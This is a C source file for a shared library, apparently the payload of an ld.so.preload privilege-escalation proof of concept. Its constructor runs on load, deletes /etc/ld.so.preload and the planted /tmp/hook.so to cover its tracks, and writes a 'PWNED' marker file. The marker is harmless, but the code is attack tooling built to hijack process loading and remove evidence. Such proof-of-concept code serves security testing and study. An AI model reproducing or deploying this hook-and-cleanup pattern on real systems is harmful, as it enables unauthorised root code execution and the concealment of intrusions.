#define _GNU_SOURCE
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

__attribute__((constructor))
static void init(void) {
  int fd;
  const char *msg = "PWNED\n";

  unlink("/etc/ld.so.preload");
  unlink("/tmp/hook.so");

  fd = open("/tmp/pwned.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
  if (fd >= 0) {
    write(fd, msg, strlen(msg));
    close(fd);
  }
}
